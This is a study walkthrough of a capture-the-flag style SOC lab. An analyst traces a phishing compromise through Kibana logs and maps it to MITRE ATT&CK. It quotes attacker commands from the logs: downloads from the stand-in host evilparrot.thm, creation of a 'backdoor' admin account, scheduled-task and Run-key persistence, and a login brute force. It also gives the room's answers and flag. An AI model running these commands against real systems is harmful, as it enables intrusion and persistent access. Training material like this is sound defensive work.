# L2 - 15.2. Servidae

### Task 1 - Introduction

In this room, we will analyze the log data from a compromised workstation using the Kibana interface. Within this room's tasks, we will explore the components of the Elastic (ELK) Stack and gain insights into the various search and filter functions available in Kibana. Our ultimate goal will be to decipher the actions executed by a malicious actor on the affected system. Additionally, to ensure that our findings are useful in practice, we will map indicators of compromise (IOCs) identified in the logs to relevant tactics and techniques outlined in the [MITRE ATT&CK](https://attack.mitre.org/) framework.

### Task 2 - The Elastic Stack

The **Elastic Stack** (commonly and formerly known as **ELK Stack**) is a collection of open-source software components developed by [Elastic](https://www.elastic.co/). The "stack" mainly consists of three core products: **Elasticsearch**, **Logstash**, and **Kibana**. When used together, the Elastic Stack becomes a very versatile toolset that can be used for a wide range of use cases, including log analysis, application performance monitoring, security analytics, and business intelligence. The stack's components are designed to work together seamlessly, allowing for the simplified **collection**, **processing**, and **analysis** of data from various sources.

![Graphic diagram of each component of the Elastic Stack - Beats, Logstash, Elasticsearch, and Kibana](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751287651154.svg)

**Elasticsearch:** As the **central** component of the Elastic Stack, **Elasticsearch** is an open-source, distributed **search and analytics engine** designed for storing and **indexing** large volumes of data. Its highly scalable system can **store** and **search** various data types, including structured, unstructured, and semi-structured data. Elasticsearch is built on top of [**Apache Lucene(opens in new tab)**](https://lucene.apache.org/), an open-source search engine library, and provides a simple REST API for indexing, searching, and analyzing data. In a typical SOC environment, an analyst could use Elasticsearch to store and index security logs, *such as firewall logs*, for fast searching and analysis.

**Logstash: Logstash** is a data **ingestion** and **processing** tool primarily used to collect, process, and transform ****data from various sources and prepare it for storage in Elasticsearch or other systems. For example, Logstash can ingest and parse logs from multiple sources and systems and then send the data to Elasticsearch for indexing and storage. Logstash is designed to handle various data types, including **logs**, **metrics**, **events**, and other structured or unstructured data. It provides an extensive collection of input, filter, and output plugins that can be used to collect data from many sources, **parse** and **transform** it, and then send it to various destinations. In the SOC environment example, an analyst could use Logstash to parse, transform, and standardize security logs from different antivirus and EDR solutions running in the enterprise.

**Kibana: Kibana** is the interactive **graphical** and **visual front-end** powering the Elastic Stack. Kibana provides a user-friendly interface that allows users to create interactive **dashboards**, **visualizations**, and **reports** based on the data stored in Elasticsearch. Along with the ability to **search** and **filter** log events, Kibana supports a variety of charts for reporting and visualization, including line charts, bar charts, pie charts, heat maps, and many others. Using Kibana as an interactive interface for data stored within Elasticsearch lets you quickly gain insights and find patterns. Combined with the rest of the Elastic Stack, Kibana is a crucial solution for analyzing and making sense of large volumes of data. In a SOC environment, Kibana would be the front-end interface for visualizing and monitoring security events in real time, such as live graphs of network traffic, top sources of security alerts, or a map showing the geolocation of potentially malicious IP addresses.

**Beats:** Using **Beats** is not mandatory in the Elastic Stack, but they can be crucial in providing efficient and secure **data collection capabilities**. Beats are lightweight data "shippers" that collect various types of data from different sources (endpoints) and can then forward that data directly to Elasticsearch or Logstash for further processing. Organizations can tailor various Beats to specific use cases, such as collecting **system logs**, **network traffic data**, or **metrics** from servers and applications. Beats have a smaller footprint than Logstash, making them more suitable for simple use cases or where resource usage is a concern, such as IoT devices or smaller systems. Logstash, on the other hand, is a more robust and complex tool for processing and transforming data, making it more suitable for complex use cases where data requires significant transformation before being stored or analyzed.

 **Answer the questions below**

> What is the name of the open-source search engine library that Elasticsearch is built on?
> 

Apache Lucene

> Which component of the Elastic Stack would you use to perform advanced filtering and processing of data before it gets stored?
> 

Logstash

 Task 3 - A Compromised Workstation: Scenario

A Compromised Workstation: Scenario - **Bill Smith**, a senior Finance Executive at *Servidae Industries*, stated that he received an email from an unknown sender containing a PDF file attachment that required his action. At first glance, this email appeared legitimate, and he downloaded and opened it without any suspicion. After some time, Bill noticed his computer was acting abnormally and contacted IT Support, claiming that his workstation was slow and freezing up intermittently. Soon after, security alerts indicated suspicious network activity and unauthorized commands executed on Bill's workstation.

A copy of the security alert from the organization's Endpoint Detection & Response (EDR) solution reads: This is an automated security alert generated by *EndDefender EDR*. Suspicious network activity and **potential** **remote access** were detected on workstation **SERVIDAE-BOB-FIN-04** within the specified time range of: **May 11, 2023 @ 18:45:00.000 to May 11, 2023 @ 19:01:00.000.**

As a **SOC Analyst** at *Servidae Industries*, it's up to you to investigate the security alert by reviewing the logs to identify the cause and nature of the suspicious activity on Bill's computer. Fortunately, the organization recently implemented an **Elastic Stack** solution, and an Elastic Agent was installed to collect logs from Bill's workstation. We have access to the Kibana dashboard, which contains logs from the time of the incident. Let's walk through the investigation and determine if there were any signs of account compromise or malicious user activity.

### Task 4 - Kibana: Basics

Discover: By default, you'll be directed to the home dashboard, which displays several options for managing the Elastic Stack and integrations. Kibana is an incredibly powerful visualization tool, and we can't cover everything it offers in this room. To remain focused on our investigation, head over to the **Discover** page, which is found by clicking the left-hand menu icon and selecting **Discover** under the **Analytics** tab.

The **Discover** tab in Kibana is a user interface that allows you to explore, search, and analyze data in real time. It is a powerful tool that helps you quickly and easily find patterns, anomalies, and trends based on log data. To accomplish this, you can search for specific terms, fields, or patterns in the data and add numerous filters to narrow down the results based on criteria such as time range, source, or type.

Time Filter: Systems and endpoints produce a massive amount of logs, so it's crucial to use filters to examine them efficiently. Kibana's **time filter**, for starters, enables you to narrow the records to a specific time range, making it easier to identify the events leading up to and during the incident.

**Note:** By default, Kibana uses your browser's local time to determine how to present log events. To achieve consistency with this walkthrough, please ensure your Timezone in Kibana is set to **Europe/London**. 

For this investigation, our team's alert mentioned that the incident occurred on **May 11, 2023,** roughly between **18:45-19:01**. Let's filter the dashboard to only include logs within that period.

By default, Kibana always shows logs from the last 15 minutes. Click the **Absolute** tab from the date window that expands. You can then select the Start date and time through the calendar and time UI or by typing in the date under the **Start date** text field. Set this to **May 11, 2023 @ 18:45:00.000.** Once set, click on the **now** button and do the same thing, this time setting an **Absolute** date and time of **May 11, 2023 @ 19:01:00.000**.

 **Answer the questions below**

> Update the date and time filter as specified. How many total hits were captured within the selected time period?
> 

 920

![image.png](L2%20-%2015%202%20Servidae/image.png)

### Task 5 - Kibana: Fields and Values

**Available Fields:** Now that we have applied our desired time range, we can start looking into the different **fields** available from our dataset. In Kibana, **fields** refer to the individual data elements or attributes extracted from the log data and are available for searching, filtering, and visualization. **Fields** can be considered as **columns** in a spreadsheet, where each row represents a log event, and each column represents a specific event attribute.

In the case of Bill's incident, we know that a malicious attacker **potentially gained remote access** to his workstation. Through this context, we can infer that the attacker likely ran commands on the system, attempted to elevate privileges, accessed files, attempted to maintain persistence, and more. For this investigation, there are several fields from the collected logs that may be interesting for us to filter on:

- **agent.name**: This field indicates the name of the software agent or workstation responsible for generating the log event.
- **event.category**: This field indicates the nature of events related to process execution or command-line activity.
- **process.command_line**: This field captures the entire command-line string of the process. You can use this field to search for specific commands an attacker may have used.
- **process.executable**: This field captures the path or name of the executable file associated with a process.
- **process.name**: This field captures the name of a process.
- **process.parent.name**: This field captures the name of the parent process.
- **related.user:** This field captures information about the user associated with an event, such as their username, ID, or other user-specific information.
- **source.ip**: This field captures the source IP address associated with a network event.
- **destination.ip**: This field captures the destination IP address associated with a network event.

All the selectable fields are under the **Available Fields** header on the left-hand pane in Kibana. Find the name of one of the above fields, hover over it, and click the **blue plus (+)** icon. This will add the field as a visual column. Additionally, you can click on any field name to bring up a window highlighting the **Top values** in the current dataset for that field. You can also search for field names directly using the **Search field names** bar at the top of the left-hand pane.

![The Kibana field selection pane, highlighting the destination.ip field and its top values](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/3b3850063c7f1ab5b10865fe5684e58b.png)

The **Top values** feature is often a quick way to infer interesting patterns or trends in the logs. For example, we can quickly determine if any IP addresses stand out, indicating the potential use of a [command-and-control (C2)](https://www.trendmicro.com/vinfo/us/security/definition/command-and-control-server) server. We can also learn which processes run most frequently on the compromised workstation or which user accounts are being accessed or created.

**Answer the questions below**

> Look at the Top values under the destination.ip field. Which IP address stands out?
> 

84.237.252.156 

![image.png](L2%20-%2015%202%20Servidae/image%201.png)

> Use an IP address lookup tool (such as [iplocation.io](http://iplocation.io/)). What country does this IP address originate from?
> 

 Latvia

![image.png](L2%20-%2015%202%20Servidae/image%202.png)

> Which process name is running the most frequently on the compromised workstation?
> 

 curl.exe

![image.png](L2%20-%2015%202%20Servidae/image%203.png)

### Task 6 - Kibana: Sorting and Filtering

**Sorting:** To start retracing the attacker's steps, we can reverse the order of the logs to show us everything from the beginning of our selected time range first, in ascending order. Click on the small **Sort** icon next to the **Columns** tab, and choose **Old-New**. The logs will be displayed from the earliest to the latest timestamp, with the oldest logs appearing at the top of the list and the most recent ones at the bottom.

![The Kibana field sorting feature highlighting the Old-New timestamp sorting option.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/fb3a18660095fa2606e9cdc720d9cda1.png)

**Field Filters:** There are still **920 results** to examine, so let's filter this down to start looking at commands that were run on the compromised workstation. Because we suspect the malicious document Bill downloaded and executed was a **Remote Access Trojan**, we should have log data showing commands run by the attacker on Bill's behalf.

Click on the **process.command_line** field in the left-hand panel and select "**Filter for field present"**. This filter will refine the results, showing only log events containing a value in the specified field. In this case, it allows us to only see log events that contain information about the specific commands that were run.

![The field filtering option in Kibana highlighting the button to filter for any logs containing a process.command_line value.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/f27f6e2589617a5176d471480b9dc562.png)

After running this filter, we should see the results in the **date histogram pane** drop dramatically to only **174** log events.

Additionally, because we are only concerned with Bill's workstation right now, we can click on **agent.name** and click the **blue plus (+)** icon next to Bill's workstation name, `SERVIDAE-BOB-FIN-04`. The total number of results will remain the same, but it is good practice if we are analyzing logs from multiple agents or sources.

![The field filtering option in Kibana highlighting the button to filter for any logs where the agent.name matches the SERVIDAE-BOB-FIN-04 agent name.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/01fc7e5adb956f081ca1cd20698d3ba5.png)

Finally, repeat the same steps to filter the **related.user** field to user **bsmith**, as we want to know what was executed by Bill Smith's user account.

![The field filtering option in Kibana highlighting the button to filter for any logs where the related.user matches the bsmith user.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/263ecf4431fccb9d85caee160a94b107.png)

**Command Line Process Analysis**

We should now be able to analyze the logs to see which commands were run. Look at the first log entry in the list, indicating the **process.name** as **powershell.exe**. This is immediately suspicious as it was executed by Bill's user account (**bsmith**).

![The log results highlighting the powershell.exe process.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/aee3aae141dcf9f5ebe647b67e89c548.png)

**Powershell.exe** is the executable file for Microsoft's Windows **PowerShell**, a command-line shell and scripting language designed for system administrators and power users. While typically used for legitimate purposes, in the context of a Finance Executive's compromised workstation, a log entry indicating that **powershell.exe** was used could be a cause for concern. Attackers often use PowerShell to execute malicious commands on compromised systems, as it provides a powerful interface for interacting with the system and executing scripts.

**Log Details**

![Highlighting the Expand icon within the Kibana log entry to view the details of the powershell.exe log entry.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/b9a150cc74353eae0c96d2c133e40264.png)

This will open the **Expanded document** modal on the right-hand side of the page. Think of the "document" as a set of key-value pairs in JSON format, which map to each available field in the log entry. When you expand a document in Kibana, you will see all the fields in the log entry and their values.

Once open, we can see many pieces of metadata attached to this log entry. By scrolling to the bottom, we can switch to the **second page**, showing us more info on which process was run. Specifically, the **message** and **process.command_line** fields show how the attacker likely gained initial access.

![The full log entry highlighting the message and process.command_line values.](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/4c476e7d501426f5875cb4fa301c866a.png)

By looking at the file's path, it is clear that Bill downloaded a PowerShell script disguised as a **PDF invoice** from the phishing email he received. We can determine that this file was a **PowerShell script** from the actual "**.ps1**" file extension. Attackers commonly use a technique called "file extension spoofing" to disguise malicious files as harmless documents to trick users into downloading and executing them.

The presence of this file executed in the logs, combined with the remote access alert we received for Bill's workstation, leads us to believe that this PowerShell script gave the attacker remote access to Bill's workstation. Next, let's analyze what actions they may have performed once on the system.

**Answer the questions below**

> What was the process ID (PID) of the potentially malicious PowerShell script?
> 

 6712

> What was the parent process name of the process that spawned powershell.exe?
> 

 explorer.exe

![image.png](L2%20-%2015%202%20Servidae/image%204.png)

### Task 7 - Indicators of Compromise: Discovery

**Discovery**

The [MITRE ATT&CK](https://attack.mitre.org/) (Adversarial Tactics, Techniques, and Common Knowledge) framework is a globally recognized knowledge base and matrix that provides a comprehensive and structured catalogue of **adversary behaviours** and **techniques**. It is designed to help organizations understand, categorize, and mitigate the tactics and techniques used by threat actors during cyberattacks.

In the context of MITRE ATT&CK, "**Discovery**" refers to the techniques and methods used by adversaries to **gather information** about the target environment, such as its network, systems, and user accounts. It involves activities that help the attackers better understand the victim's infrastructure and **identify potential vulnerabilities** or **opportunities** for further exploitation.

Scrolling down our current dataset reveals some interesting commands the attacker appears to have run once they gained the initial access:

![A list of the logs containing the commands: whoami.exe, HOSTNAME.EXE, ipconfig.exe, NETSTAT.EXE, and tasklist.exe](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/97b7d5aed4b6c40aedb94e14c04ee55e.png)

Like running PowerShell, system administrators and legitimate users commonly use the above commands to manage and troubleshoot Windows systems. However, combined with other suspicious activity, these logs appear to be indicators of compromise (IOCs). The attacker is likely using these commands to gather information about the system and identify potential vulnerabilities or targets. It's doubtful that Bill from Finance would have run these commands in the command line.

This is very common in the "enumeration phase" of an attack on an internal network. The information provided by running these commands can help the attacker identify the type of system they have gained access to and determine what kind of access they have to mount further attacks, gain persistence, or move laterally through the network.

**Downloading Files for Automated Discovery**

Moving further down, we see a very suspicious PowerShell cmdlet: `powershell -c Invoke-WebRequest`

![The log event containing the PowerShell Invoke-WebRequest cmdlet](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/43274ab81bdc8a0455c327cd671b1ced.png)

The **Invoke-WebRequest** cmdlet retrieves data from a web server and can be used to download files, interact with REST APIs, and perform other HTTP/HTTPS operations. It can be used for legitimate purposes like the other commands we've covered. However, attackers can also use the Invoke-WebRequest cmdlet to **download malicious files** or **exfiltrate data** from a compromised system. To verify, expand the log in the above image and look at the **process.command_line** field.

Take a look at the entire command that was run:

`powershell -c Invoke-WebRequest -Uri "http://evilparrot.thm/winPEASany.exe" -OutFile "winPEAS.exe"`

From this output, it appears the attacker used the **Invoke-WebRequest** cmdlet to download the "**winPEASany.exe**" file from the attacker's server, saving it as **winPEAS.exe**. If you're unfamiliar with **winPEAS**, a quick Google search will lead you to the [winPEAS GitHub README(opens in new tab)](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/README.md), which describes it as a script that searches for possible paths to escalate privileges on Windows hosts. It can quickly identify potential privilege escalation paths by looking for misconfigured scheduled tasks, insecure registry keys, and other common vulnerabilities.

Automated enumeration tools like winPEAS are quite common for an attacker to run (if they can get them on the compromised host without detection), and this is a very telling indicator of compromise on Bill's workstation.

**Registry Queries**

After executing winPEAS.exe, it appears the attacker found a potential avenue for privilege escalation from the script's output and made some queries to the Windows Registry to validate. The Windows Registry is a hierarchical database that stores configuration settings and options for the Windows operating system, users, policies, and installed applications. These queries are identified by the `reg query` command being run by **reg.exe**.

![The two long entries containing registry query commands](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/3d2f8be0c7a59c8d0c97515fb5b692b7.png)

Specifically, the attacker is querying the registry to see if the **AlwaysInstallElevated** entry is set. This entry determines whether users can install programs or updates on the system with elevated privileges, which is a security risk if set without proper controls. This is a well-known **privilege escalation** method and is documented in this [Juggernaut-Sec blog(opens in new tab)](https://juggernaut-sec.com/alwaysinstallelevated/) if you're interested in how it works.

Next, we'll look for indicators that this privilege escalation method was used. If the attacker managed to gain higher levels of access to Bill's system, they could perform more malicious activities, such as creating backdoors for persistent access or modifying system configurations.

**Answer the questions below**

> What is the domain name of the attacker's server hosting the winPEAS executable?
> 

evilparrot.thm

![image.png](L2%20-%2015%202%20Servidae/image%205.png)

> What is the full path of the HKEY_LOCAL_MACHINE registry entry that was queried?
> 

 HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\Installer

![image.png](L2%20-%2015%202%20Servidae/image%206.png)

### Task 8 - Indicators of Compromise: Privilege Escalation

**Privilege Escalation**

In the context of MITRE ATT&CK, "**Privilege Escalation**" refers to a tactic used by adversaries to **obtain higher access privileges** within a compromised system or network. It involves using techniques and exploiting misconfigurations to elevate privileges from the initial compromised state to gain more control and access to sensitive resources, data, or functionality.

Privilege escalation is typically performed after an adversary has gained an initial foothold or unauthorized access to a system. By escalating privileges, adversaries increase their ability to move laterally within a network, access sensitive data, execute malicious actions, and potentially evade detection by security controls. Understanding and detecting privilege escalation techniques is crucial for effective defence and mitigation against advanced attackers.

**Using KQL to Identify Privilege Escalation**

Now that we've identified a privilege escalation path that the attacker likely took, we can confirm this theory by going deeper into the logs. By researching the **AlwaysInstallElevated** privilege escalation technique, it appears that it is commonly exploited by an attacker acquiring and executing a malicious **MSI** file, which is then run with elevated privileges, even if the user running the MSI file is not an administrator. An **MSI (Microsoft Installer)** file is a format used to install programs on Windows systems.

Commonly, an attacker can craft a malicious MSI installer that will create an elevated (privileged) connection back to the attacker or install a program that creates an administrator "backdoor" account on the system with a username and password set by the attacker.

We can use another method of filtering data in Kibana - **KQL (Kibana Query Language)**. KQL is a search method that allows you to directly search for specific fields, values, or patterns in your data and combine multiple search conditions using Boolean logic. In this scenario, we can search to pull any logs containing "**msi**" in the **process.command_line** field. We should see that the attacker acquired (downloaded) and executed a malicious MSI file if our instincts were correct. The syntax we can type in the "**Filter your data using KQL syntax**" search bar is the following:

`process.command_line: *msi*`

This query will match any log event where the **process.command_line** field contains the substring "**msi**." The ***** character is a wildcard that matches zero or more characters.

![The Kibana search field, highlighting the process.command_line: *msi* KQL search query](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/83a70c0f7f7c4c42080baa42a746c192.png)

Once the query has been entered, press `Enter` or click "**Update**." There should be three results returned:

![The log events containing the PowerShell Invoke-WebRequest command and the execution of the adminshell.msi file](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/16a6949bb96edf40f96ce5f83ab5f674.png)

The first result appears to be using the PowerShell **Invoke-WebRequest** cmdlet again to download the malicious MSI file. The second event log seems to execute the malicious file using **msiexec.exe** - the utility used to install .msi files. To validate this, we'll need to expand each of these entries to view the entire **process.command_line** field.

Executing this file likely gave the attacker an **elevated shell (command line)** on the compromised workstation. Because of this, we'll have to change some filters to ensure we can see those elevated log events in the next task.

Answer the questions below

> What is the name of the malicious .msi file?
> 

adminshell.msi

![image.png](L2%20-%2015%202%20Servidae/image%207.png)

### Task 9 - Indicators of Compromise: Persistence

**Persistence:** In the context of MITRE ATT&CK, "**Persistence**" refers to the tactics and techniques used by adversaries to maintain long-term access to a compromised system or network, even after initial access. After achieving elevated access on a compromised system, an attacker typically looks for ways to maintain their access and gain persistence.

Gaining persistence typically involves establishing a **foothold** or a **backdoor** on the system, often through **creating a new user account**, **modifying system settings** or files, installing a **rootkit**, or **scheduling a task**. By gaining persistence, attackers can continue exfiltrating data, spreading malware, and performing other malicious activities without detection.

As mentioned in the previous task, the attacker likely exploited the **AlwaysInstallElevated** registry setting to achieve an elevated command shell on Bill's compromised workstation. Because of this, we'll have to change the filters we currently have set. This is because when a process runs with elevated privileges, it typically runs in the context of the "SYSTEM" user account.

First, let's clear the `process.command_line: *msi*` KQL filter, as we need to expand our scope (ensure to click the green **Update** icon after clearing the search bar). Next, change the **related.user** field filter from **bsmith** to **SYSTEM**. You can do this by removing the existing filter and adding it again with **SYSTEM** as the filter this time.

![The Kibana filter pane highlighting the removal of the related.user: bsmith filter](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/76d5d72f00254d21ae209fffe1a9aa8e.png)

![The Kibana filter pane highlighting the addition of the related.user: SYSTEM filter](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/7516ec0bbebce401532373ef276d04f3.png)

**Persistence: Creating Administrator Accounts**

Briefly looking at the histogram chart at the top of our dashboard shows a small spike of activity at **18:54:00**, which is right around the time the attacker achieved elevated access. A histogram chart displays the frequency of data within each time block as a bar, with each bar representing a separate time block. Click on the time block for **18:54:00**, which will update the time filter and narrow down the results even further.

![The histogram timeline in Kibana, highlighting the spike of events at 18:54](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/2470f07c6dd8b995131f3abbcacf7226.png)

We can immediately see some **suspicious** commands being executed at **18:54:04**. The specific command is the `net user` command. The **net user** command is used in Windows to manage and **create user accounts**. The entire command run (by expanding the log event) shows that a new user account was created, the password was set never to expire, and password changes were disallowed.

![The log events indicating the use of the net user and net localgroup commands](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/56aebfd27ce53dfc512b101a224f6c47.png)

`net  user backdoor backdoor /add /expires:never /passwordchg:no`

The second highlighted command `net localgroup Administrators` adds the newly created user to the local **Administrators** group on the compromised system. Putting these commands together, the attacker created a new administrative user that they can use to maintain privileged access to Bill's workstation, even if their original method of compromise (Invoice.pdf.ps1) is discovered and removed.

**Persistence: Task Scheduling**

Let's continue by reverting to our original timeline to see the rest of the events. To do so, click on the **calendar icon**, and select "**May 11, 2023 @ 18:45:00.000 to May 11, 2023 @ 19:01:00.000**" under "**Recently used date ranges**":

![The date and time selection panel in Kibana, highlighting the selection of the original 18:45 - 19:01 timeline](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/3123ca9f93363ec72d533b09ab6b7203.png)

Additionally, remove the **related.user** filter as we are still interested in any processes the bsmith user executed. Then click on the next spike of records at **18:56:30** to drill into this time frame. Breaking up the logs in this way can help to improve the efficiency of log analysis by allowing you to focus on specific periods or events of interest.

![The histogram timeline in Kibana, highlighting the spike of events at 18:56:30](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/8e8cebba126ab241c3f23cb49f08d7f5.png)

Immediately, we see the use of the **Invoke-WebRequest** cmdlet that we're accustomed to now. The attacker appears to have downloaded a file named `beacon.bat` from the `http://evilparrot.thm` server. A **.bat** (short for "batch") file is a script file used in Windows to automate tasks. It contains a series of commands that can be executed in sequence by the command-line interpreter.

The name "**beacon**" may refer to a **command and control (C2)** technique used by attackers to maintain persistence and communicate with a compromised system. A beacon may periodically send signals or "pings" to a C2 server to receive commands or exfiltrate data.

![The log events indicating the execution of the beacon.bat file](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/85d6c776d57a766277e7e49bd697edcc.png)

After several log events indicating the download, it looks like the attacker was running the **beacon.bat** file, which was immediately followed by several **cURL** commands, likely sending data or signals to the `http://evilparrot.thm` server.

![The histogram timeline in Kibana, highlighting the events at 18:57:00](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/4b375ea0c8434ddc7b9d282a22ba8eae.png)

Reverting to our original timeline once again and narrowing down the next time block to **18:57:00**, we see the following interesting command - the `schtasks` command.

![The log event highlighting the use of the schtasks command](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/8493ea1f1ba62898c2ae8bbcb2788700.png)

As mentioned earlier, attackers often use **schtasks.exe** (Windows Task Scheduler) to maintain persistence on a compromised system. By creating a scheduled task that runs a malicious script or executable at a specific time or interval, an attacker can ensure that their malware or backdoor is executed automatically, even if the system is rebooted or the attacker loses initial access to the system.

Based on the entire command below, it appears that the attacker created a new automated task called "**Beacon**," which runs the **beacon.bat** file **every minute** as the **System** (elevated administrator) user:

`schtasks /create /tn "Beacon" /tr "C:\Users\bsmith\Desktop\beacon.bat" /sc minute /mo 1 /ru "System"`

**Persistence: Registry Editing**

The last persistence method we can observe is related to the **Windows Registry** again and occurs directly after the schtasks.exe event log.

![The log events highlighting the use of the reg add and reg query commands](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/5159f1a54a2a13de1054433cbee116f7.png)

`reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "BackdoorShell" /t REG_SZ /d "C:\Users\bsmith\Desktop\adminshell.msi" /f`

By expanding this log event, we can quickly determine that the attacker accessed the Windows Registry and **added** (`reg add`) a new entry. The Windows registry is a central database that stores important configuration details about the operating system and its applications. By modifying the registry this way, attackers can create a persistent foothold on the system to **maintain access**, even after a reboot or system update.

In this case, the attacker added a new entry to the "**Run**" key, which causes the **adminshell.msi** file to be executed automatically each time Bill logs in. As we recall earlier, the adminshell.msi file is a malicious file created by the attacker to spawn a remote shell with elevated permissions.

With everything we have analyzed so far, it appears quite apparent that an attacker was able to gain an initial foothold into Bill's workstation, used discovery techniques to identify an avenue of privilege escalation, and made several configuration changes to create backdoors and maintain persistence on the compromised system.

**Answer the questions below**

> What is the name of the user account that the attacker created to maintain privileged access?
> 

 backdoor

> What is the flag sent via cURL requests to the evilparrot.thm server?
> 

THM{C4N_y0U_h34r_m3}

![image.png](L2%20-%2015%202%20Servidae/image%208.png)

> What is the name of the registry value that the attacker added?
> 

BackdoorShell

check process command line 

### Task 10 - Indicators of Compromise: Lateral Movement

**Lateral Movement**

In the context of MITRE ATT&CK, "**Lateral Movement**" refers to the techniques and methods used by adversaries to pivot through multiple systems and accounts and explore the network to gain access to their target.

Once an attacker has gained initial access to a workstation, they may use lateral movement techniques to **explore the network** and find other systems to compromise. This may involve leveraging vulnerabilities or weaknesses in network protocols or software, using stolen credentials, passing hashes, or hijacking existing sessions to move from one system to another.

**Network Enumeration**

The first curious log entry that suggests the attacker might be preparing to move laterally can be found in the fourth log event within our current filter:

![The log event indicating the use of the ping command](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/db45e7c400e08b9ba456114e6fc208b9.png)

`ping payroll.servidae.internal`

The **"ping"** command is a standard networking tool used to test the connectivity between two devices on a network via the ICMP protocol. This does not indicate lateral movement or malicious activity; however, the larger pattern of suspicious activity we have found in the logs supports the idea that the attacker is attempting to test connectivity to other internal resources.

Because Bill is a Finance Executive, we can infer that the **payroll.servidae.internal** website is an internal payroll tool Servidae uses. If an attacker managed to use Bill's compromised workstation to pivot and gain access to an internal payroll system, the consequences of **data exfiltration and tampering** could be detrimental.

**Lateral Movement: Internal Resources**

To investigate deeper, let's reset our time range to where it was initially but change the **Start date** to **May 11, 2023 @ 18:57:30.000**. This way, we'll see just the remaining logs captured.

![The date and time panel in Kibana, highlighting the starting date and time of May 11, 2023 @ 18:57:30.000](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/9c008ddea2aed1c6668eff2e4a8e0141.png)

Immediately after updating the timeline, we start to see several logs attempting to make **cURL** requests to the **payroll.servidae.internal** website at the `http://payroll.servidae.internal` URL:

![The log events indicating continuous curl commands being run against the payroll web server with incrementing password attempts](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/873572037c15093893bf06dfd95afcaf.png)

To filter out unnecessary repeating logs (*like the beacon cURL commands*), let's add the following **KQL query** to our results:

`process.name : "curl.exe" AND NOT process.command_line : *beacon*`

![The KQL search field](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/2ea9369882b2faf0a2c1bdaff3d60777.png)

Along with filtering out the results, this KQL query demonstrates that:

1. We can **combine** multiple statements using **AND + OR** operators.
2. We can use **wildcard** values "" to match fields that *contain* values rather than *equal* them.
3. We can **exclude** specific results by using "**NOT**" - in this case, we exclude any command-line result containing the word "beacon".

**Internal Server Brute-Force**

After adding the above KQL query to our results, we now get a clearer picture of what the attacker attempted to do to access the internal payroll website. It appears that the attacker conducted a **brute-force login attack**, as the logs show a long list of `POST` requests made to the server. The request parameters indicate that the attacker is attempting to submit the login form (`submit=submit`) using the user account "bsmith" (`username=bsmith`).

Each log event shows that the attacker is incrementing password attempts (`password=Pass3`, `password=Pass4`, `password=Pass5`, etc.), which is a clear sign of a brute-force attack.

Fortunately, we will not have to comb through each attempt to identify if there was any successful access because we were given further information from the development team that the internal payroll website responds with a **session cookie** named "**PHPSESSID**" for any successful logins. Any subsequent request to the payroll server must **include** that cookie to remain logged in. Armed with this knowledge, we can craft a simple **KQL query** to return log events containing that cookie in the request:

- `PHPSESSID*`

Filtering with this query should return two successful logins from the attacker:

![The KQL search field highlighting the query of *PHPSESSID*](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/d0c8bd23801a1fa2856eb436d3ec4b62.png)

Internal Server Data Exfiltration

Now that we know the attacker brute-forced their way into the internal payroll website as the Bill Smith (bsmith) user, we need to identify which **directories** or **files** they may have accessed on this web server after authenticating.

Typically, we could leverage additional logs collected from the **nginx server** hosting the internal payroll website. This would provide us with much more detail about each HTTP request, parameter, and source; however, that approach is beyond the scope of this room, and we will stick with the workstation's agent log events.

In our case, let's use the following **KQL query**:

`process.name: "curl.exe" AND NOT process.command_line: *beacon* AND process.command_line: *http\://payroll.servidae.internal/*`

This is essentially the same query we used above but with an additional **AND** statement to only return log events where the attacker accessed a directory *under* the web server's root (using a wildcard ***** after the backslash **/**).

This will return three relevant results. The first two results show the attacker accessing the **/employee-payroll.php** webpage, which likely contains sensitive internal information only meant for the Finance department.

![The log event highlighting the attacker accessing the /employee-payroll.php webpage on the payroll web server](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/52900d4ae31a48281ac84d2ebaac10f8.png)

